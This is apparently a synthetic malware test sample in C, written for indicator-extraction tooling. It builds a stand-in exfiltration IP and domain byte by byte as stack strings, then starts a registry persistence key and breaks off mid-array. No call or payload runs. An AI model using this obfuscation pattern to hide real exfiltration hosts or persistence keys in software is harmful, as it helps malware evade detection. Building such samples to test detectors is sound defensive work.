/*
 * sample_08_stack.c  –  SYNTHETIC MALWARE SAMPLE (safe, no real threat)
 * Obfuscation level : STACK STRINGS (all IoCs)
 * Simulates        : Fully stack-string obfuscated exfil agent
 */
#include <stdio.h>

void exfil_agent(void) {
    /* Exfil server IP */
    char exfil_ip[14];
    exfil_ip[0] = 0x31; /* '1' */
    exfil_ip[1] = 0x39; /* '9' */
    exfil_ip[2] = 0x38; /* '8' */
    exfil_ip[3] = 0x2e; /* '.' */
    exfil_ip[4] = 0x35; /* '5' */
    exfil_ip[5] = 0x31; /* '1' */
    exfil_ip[6] = 0x2e; /* '.' */
    exfil_ip[7] = 0x31; /* '1' */
    exfil_ip[8] = 0x30; /* '0' */
    exfil_ip[9] = 0x30; /* '0' */
    exfil_ip[10] = 0x2e; /* '.' */
    exfil_ip[11] = 0x37; /* '7' */
    exfil_ip[12] = 0x37; /* '7' */
    exfil_ip[13] = '\0';

    /* Exfil server domain */
    char exfil_dom[21];
    exfil_dom[0] = 0x65; /* 'e' */
    exfil_dom[1] = 0x78; /* 'x' */
    exfil_dom[2] = 0x66; /* 'f' */
    exfil_dom[3] = 0x69; /* 'i' */
    exfil_dom[4] = 0x6c; /* 'l' */
    exfil_dom[5] = 0x2e; /* '.' */
    exfil_dom[6] = 0x73; /* 's' */
    exfil_dom[7] = 0x74; /* 't' */
    exfil_dom[8] = 0x61; /* 'a' */
    exfil_dom[9] = 0x63; /* 'c' */
    exfil_dom[10] = 0x6b; /* 'k' */
    exfil_dom[11] = 0x2d; /* '-' */
    exfil_dom[12] = 0x6c; /* 'l' */
    exfil_dom[13] = 0x61; /* 'a' */
    exfil_dom[14] = 0x62; /* 'b' */
    exfil_dom[15] = 0x2e; /* '.' */
    exfil_dom[16] = 0x74; /* 't' */
    exfil_dom[17] = 0x65; /* 'e' */
    exfil_dom[18] = 0x73; /* 's' */
    exfil_dom[19] = 0x74; /* 't' */
    exfil_dom[20] = '\0';

    /* Registry persistence key */
    char reg_key[68];
    reg_key[0] = 0x48; /* 'H' */
    reg_key[1] = 0x4b; /* 'K' */
    reg_key[2] = 0x4c; /* 'L' */
    reg_key[3] = 0x4d; /* 'M' */
    reg_key[4] = 0x5c; /* '\' */
